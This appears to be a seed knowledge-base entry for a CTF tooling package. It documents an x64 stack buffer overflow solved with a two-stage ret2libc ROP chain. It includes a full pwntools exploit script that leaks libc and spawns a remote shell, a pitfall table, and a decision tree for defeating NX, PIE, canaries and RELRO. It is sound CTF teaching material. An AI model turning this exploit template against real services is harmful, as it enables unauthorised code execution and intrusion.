# [seed] CTF Pwn — x64 stack overflow + ROP chain to call system

## Scenario category
CTF / binary exploitation

## Target overview
A 64-bit ELF with an out-of-bounds `read()` into a stack buffer. The host has NX (non-executable stack) but no PIE and no stack canary. Use ROP gadgets to call libc `system("/bin/sh")` and get a shell.

## Full execution chain

1. Basic recon
   ```bash
   file vuln          # ELF 64-bit, dynamically linked, not stripped
   checksec vuln      # NX enabled, No PIE, No Canary, Partial RELRO
   strings vuln | grep -i 'flag\|/bin/sh\|system'
   ```
2. Inspect main in IDA / Ghidra → find `read(0, buf, 0x100)` but `buf` is only 0x40 bytes
3. Compute the overflow offset
   ```bash
   pwndbg> cyclic 200
   # Feed it to the target, then check RSP after the crash
   pwndbg> cyclic -l 0x6161616c
   # offset = 72
   ```
4. Since there is no PIE, PLT and GOT addresses are fixed
5. Stage one (no libc info): leak `puts@GOT` contents to compute the libc base
   ```python
   payload  = b'A' * 72
   payload += p64(POP_RDI)
   payload += p64(elf.got['puts'])
   payload += p64(elf.plt['puts'])
   payload += p64(elf.symbols['main'])     # return to main for a second round
   ```
6. Receive the puts output and identify the libc version (look it up with libc-database)
7. Stage two: build system("/bin/sh")
   ```python
   payload  = b'A' * 72
   payload += p64(POP_RDI) + p64(libc_base + libc.search(b'/bin/sh').next())
   payload += p64(libc_base + libc.symbols['system'])
   ```
8. Get a shell → cat flag

## Pitfall log

| Problem | Cause | Fix | Time spent |
|------|------|---------|------|
| Program crashes after ROP into system, no shell | Stack not 16-byte aligned (Ubuntu 18.04+ is strict about movaps) | Add a ret gadget before system as padding | 30min |
| Works locally, fails remotely | libc version mismatch | Leak one function address via puts → look up the exact version on libc-database | 40min |
| pwntools recv hangs | Program used setbuf(NULL) for output but stderr buffering was not disabled remotely | Use sendlineafter / recvuntil for precise synchronization | 15min |
| SIGPIPE as soon as it hits remote | Stage-two payload still using the previous io object | After `process` / `remote`, io must reuse the same connection; once the main process dies it is over | 20min |
| ROPgadget output too large | Tool lists all gadgets by default | `ROPgadget --binary vuln --only "pop\|ret"` to filter | 5min |

## Toolchain findings

- **pwntools** is the de facto standard for writing exploits in Python (`from pwn import *`)
- **pwndbg** is 10x stronger than stock GDB (ships cyclic / vmmap / heap commands)
- **ROPgadget** vs **ropper**: ropper output is friendlier and supports searching syscall chains
- **libc-database** matches the exact libc version from one leaked libc function address
- **one_gadget** finds a libc gadget that directly execve("/bin/sh"), shorter than manual ROP

## Key code/commands

Full exploit template:

```python
#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./vuln')
libc = ELF('./libc.so.6')

POP_RDI = 0x401243   # ROPgadget --binary vuln | grep "pop rdi"
RET     = 0x40101a   # for stack alignment

def exp():
    io = remote('chal.example.com', 31337)
    # io = process('./vuln')

    # Stage 1: leak puts@GOT
    payload  = b'A' * 72
    payload += p64(POP_RDI) + p64(elf.got['puts'])
    payload += p64(elf.plt['puts'])
    payload += p64(elf.symbols['main'])

    io.sendlineafter(b'> ', payload)
    leak = u64(io.recvline().strip().ljust(8, b'\x00'))
    libc.address = leak - libc.symbols['puts']
    log.success(f'libc base = {hex(libc.address)}')

    # Stage 2: system('/bin/sh')
    bin_sh = next(libc.search(b'/bin/sh'))
    payload  = b'A' * 72
    payload += p64(RET)             # 16-byte stack alignment
    payload += p64(POP_RDI) + p64(bin_sh)
    payload += p64(libc.symbols['system'])

    io.sendlineafter(b'> ', payload)
    io.interactive()

if __name__ == '__main__':
    exp()
```

## Improvement suggestions for this package

- `competition-reverse-pwn` in CTF-Sandbox-Orchestrator should add `pwn-rop-cheatsheet.md` turning this flow into a template
- Add pwntools / pwndbg / one_gadget to the bootstrap manifest

## Reusable patterns/script snippets

**ROP exploitation decision tree**:

```text
checksec → inspect mitigations
├── No NX → straight shellcode (old-school)
├── NX + No PIE → classic ret2libc
├── NX + PIE + No Canary → leak PIE base first → ret2libc
├── Canary present → first find a way to leak the Canary (format string / off-by-one)
└── Full RELRO + Canary + PIE → hard; common approaches: fork without ASLR re-randomization / __libc_start_main / SROP
```

**libc leak → standard two-stage exploit payload**:

```text
Stage 1: leak puts@GOT → compute libc base → return to main
Stage 2: pop rdi; "/bin/sh"; ret; system
```

## Evolution actions
- [ ] Add a pwn cheat sheet page to the CTF orchestrator
- [ ] Add pwntools / pwndbg / one_gadget to bootstrap-manifest
- [ ] Reference this case from reverse-engineering/tools-dynamic.md

## Environment info
- Kali 2026.x / Ubuntu 22.04
- pwntools 4.x, latest pwndbg, ROPgadget 7.x
- libc versions: glibc 2.31 / 2.35 (common in CTFs)
- Target arch: x86_64

## Sanitization requirements
This entry is seed data written from public CTF technique patterns and involves no real challenge or closed-source system.
